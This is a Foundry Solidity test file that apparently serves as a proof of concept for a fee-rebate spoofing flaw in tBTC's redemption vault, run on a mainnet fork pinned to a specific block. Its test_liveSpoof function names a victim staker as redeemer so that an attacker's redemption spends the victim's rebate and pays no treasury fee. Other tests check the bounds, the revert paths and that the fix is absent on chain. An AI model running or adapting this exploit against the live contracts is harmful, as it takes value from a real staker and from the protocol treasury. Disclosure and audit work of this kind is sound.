// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}
interface ITBTCVault {
    function unmintAndRedeem(uint256 amount, bytes calldata redemptionData) external;
}
interface IRebateStaking {
    function getAvailableRebate(address user) external view returns (uint64);
    function getRebateLength(address user) external view returns (uint256);
    function getStake(address user) external view returns (uint96);
    function isRebateAuthorized(address,address) external view returns (bool);
}
interface IBridge {
    struct RedemptionRequest {
        address redeemer;
        uint64 requestedAmount;
        uint64 treasuryFee;
        uint64 txMaxFee;
        uint32 requestedAt;
    }
    function pendingRedemptions(uint256 key) external view returns (RedemptionRequest memory);
    function activeWalletPubKeyHash() external view returns (bytes20);
    function redemptionParameters() external view returns (uint64,uint64,uint64,uint64,uint32,uint96,uint32);
}

contract LiveVerifyTest is Test {
    address constant TBTC = 0x18084fbA666a33d37592fA2633fD49a74DD93a88;
    address constant VAULT = 0x9C070027cdC9dc8F82416B2e5314E11DFb4FE3CD;
    address constant BRIDGE = 0x5e4861a80B55f035D899f66772117F00FA0E8e7B;
    address constant REBATE = 0x0184739C32edc3471D3e4860c8E39a5f3Ff85A45;
    address constant VICTIM = 0x161537090510614dB39D451c84916E7A111464bc;
    bytes20 constant WALLET_PKH = bytes20(0x08E48c9d5929486D945594Fe9a8FA465ab608F1d);
    // Live main UTXO at block 26682323: display tx 0x233cd513...31e3 reversed to internal order
    bytes32 constant MAIN_UTXO_TX = 0xe331773fa29de036e722b8ada2afb1d534e8391669f67ed46b3dc2b313d53c23;
    uint32 constant MAIN_UTXO_IDX = 0;
    uint64 constant MAIN_UTXO_VAL = 202091080425;
    uint256 constant PINNED_BLOCK = 26682323;
    uint64 constant FEE_DIVISOR = 500;

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), PINNED_BLOCK);
    }

    function _data(address redeemer, bytes memory script) internal pure returns (bytes memory) {
        return abi.encode(redeemer, WALLET_PKH, MAIN_UTXO_TX, MAIN_UTXO_IDX, MAIN_UTXO_VAL, script);
    }
    function _key(bytes memory script) internal pure returns (uint256) {
        return uint256(keccak256(abi.encodePacked(keccak256(script), WALLET_PKH)));
    }
    function _script(uint160 tag) internal pure returns (bytes memory) {
        return abi.encodePacked(hex"160014", bytes20(tag));
    }

    function test_liveSpoof() public {
        address attacker = address(0xA11CE);
        bytes memory script = _script(uint160(0x1111111111111111111111111111111111111111));
        uint64 amountSat = 1_240_000_000;
        uint256 amountTbtc = uint256(amountSat) * 1e10;
        uint64 expectedFee = amountSat / FEE_DIVISOR;
        uint64 rebateBefore = IRebateStaking(REBATE).getAvailableRebate(VICTIM);
        assertGt(rebateBefore, expectedFee);
        uint256 lenBefore = IRebateStaking(REBATE).getRebateLength(VICTIM);
        deal(TBTC, attacker, amountTbtc, true);
        vm.startPrank(attacker);
        IERC20(TBTC).approve(VAULT, amountTbtc);
        ITBTCVault(VAULT).unmintAndRedeem(amountTbtc, _data(VICTIM, script));
        vm.stopPrank();
        IBridge.RedemptionRequest memory r = IBridge(BRIDGE).pendingRedemptions(_key(script));
        assertEq(r.treasuryFee, 0);
        assertEq(r.redeemer, VICTIM);
        assertEq(r.requestedAmount, amountSat);
        assertEq(IRebateStaking(REBATE).getRebateLength(VICTIM), lenBefore + 1);
        assertEq(rebateBefore - IRebateStaking(REBATE).getAvailableRebate(VICTIM), expectedFee);
        emit log_named_uint("live_spoof_treasuryFee_sat", r.treasuryFee);
        emit log_named_uint("victim_rebate_before", rebateBefore);
        emit log_named_uint("victim_rebate_after", IRebateStaking(REBATE).getAvailableRebate(VICTIM));
        emit log_named_uint("victim_rebate_len_after", IRebateStaking(REBATE).getRebateLength(VICTIM));
    }

    function test_negativeCanonicalPaysFee() public {
        address attacker = address(0xA11CE);
        bytes memory script = _script(uint160(0x2222222222222222222222222222222222222222));
        uint64 amountSat = 1_240_000_000;
        uint256 amountTbtc = uint256(amountSat) * 1e10;
        deal(TBTC, attacker, amountTbtc, true);
        vm.startPrank(attacker);
        IERC20(TBTC).approve(VAULT, amountTbtc);
        ITBTCVault(VAULT).unmintAndRedeem(amountTbtc, _data(attacker, script));
        vm.stopPrank();
        IBridge.RedemptionRequest memory r = IBridge(BRIDGE).pendingRedemptions(_key(script));
        assertEq(r.treasuryFee, amountSat / FEE_DIVISOR);
        assertEq(r.redeemer, attacker);
        emit log_named_uint("canonical_treasuryFee_sat", r.treasuryFee);
    }

    function test_negativeStaleUtxoReverts() public {
        address attacker = address(0xA11CE);
        bytes memory script = _script(uint160(0x3333333333333333333333333333333333333333));
        uint64 amountSat = 1_240_000_000;
        uint256 amountTbtc = uint256(amountSat) * 1e10;
        deal(TBTC, attacker, amountTbtc, true);
        // stale dossier main UTXO tx from block 26675098
        bytes memory stale = abi.encode(VICTIM, WALLET_PKH, bytes32(0xac7e65325aaaf54d0b2456ce45c6a3443268bebce57ca302cca57980057109d5), uint32(0), uint64(201360943866), script);
        vm.startPrank(attacker);
        IERC20(TBTC).approve(VAULT, amountTbtc);
        vm.expectRevert(bytes("Invalid main UTXO data"));
        ITBTCVault(VAULT).unmintAndRedeem(amountTbtc, stale);
        vm.stopPrank();
    }

    function test_negativeZeroRebateStakerPaysFullFee() public {
        address attacker = address(0xA11CE);
        address noStake = address(0xB0B);
        bytes memory script = _script(uint160(0x4444444444444444444444444444444444444444));
        uint64 amountSat = 1_240_000_000;
        uint256 amountTbtc = uint256(amountSat) * 1e10;
        assertEq(IRebateStaking(REBATE).getAvailableRebate(noStake), 0);
        deal(TBTC, attacker, amountTbtc, true);
        vm.startPrank(attacker);
        IERC20(TBTC).approve(VAULT, amountTbtc);
        ITBTCVault(VAULT).unmintAndRedeem(amountTbtc, _data(noStake, script));
        vm.stopPrank();
        IBridge.RedemptionRequest memory r = IBridge(BRIDGE).pendingRedemptions(_key(script));
        assertEq(r.treasuryFee, amountSat / FEE_DIVISOR);
    }

    function test_negativeFixAbsentOnChain() public {
        (bool ok,) = REBATE.call(abi.encodeWithSignature("isRebateAuthorized(address,address)", VICTIM, VAULT));
        assertFalse(ok, "fix selector unexpectedly present");
        (bool ok2,) = REBATE.call(abi.encodeWithSignature("setRebateAuthorization(address,bool)", VAULT, true));
        assertFalse(ok2, "fix setter unexpectedly present");
    }

    function test_negativeBelowDustReverts() public {
        address attacker = address(0xA11CE);
        bytes memory script = _script(uint160(0x5555555555555555555555555555555555555555));
        uint64 amountSat = 899_999;
        uint256 amountTbtc = uint256(amountSat) * 1e10;
        deal(TBTC, attacker, amountTbtc, true);
        vm.startPrank(attacker);
        IERC20(TBTC).approve(VAULT, amountTbtc);
        vm.expectRevert(bytes("Redemption amount too small"));
        ITBTCVault(VAULT).unmintAndRedeem(amountTbtc, _data(VICTIM, script));
        vm.stopPrank();
    }

    function test_exhaustCapBoundsRebate() public {
        address attacker = address(0xA11CE);
        bytes memory script = _script(uint160(0x6666666666666666666666666666666666666666));
        uint64 rebateBefore = IRebateStaking(REBATE).getAvailableRebate(VICTIM);
        // choose amount so 0.2% fee > current cap
        uint64 amountSat = uint64((uint256(rebateBefore) + 10_000) * FEE_DIVISOR);
        uint256 amountTbtc = uint256(amountSat) * 1e10;
        deal(TBTC, attacker, amountTbtc, true);
        vm.startPrank(attacker);
        IERC20(TBTC).approve(VAULT, amountTbtc);
        ITBTCVault(VAULT).unmintAndRedeem(amountTbtc, _data(VICTIM, script));
        vm.stopPrank();
        IBridge.RedemptionRequest memory r = IBridge(BRIDGE).pendingRedemptions(_key(script));
        uint64 expectedFee = amountSat / FEE_DIVISOR;
        assertEq(r.treasuryFee, expectedFee - rebateBefore);
        assertEq(IRebateStaking(REBATE).getAvailableRebate(VICTIM), 0);
    }

    function test_viewState() public {
        (uint64 dust, uint64 divisor, uint64 txMax, uint64 txMaxTotal, uint32 timeout,,) = IBridge(BRIDGE).redemptionParameters();
        emit log_named_uint("dust", dust);
        emit log_named_uint("feeDivisor", divisor);
        emit log_named_uint("txMaxFee", txMax);
        emit log_named_uint("txMaxTotalFee", txMaxTotal);
        emit log_named_uint("timeout", timeout);
        emit log_named_uint("victim_available", IRebateStaking(REBATE).getAvailableRebate(VICTIM));
    }
}
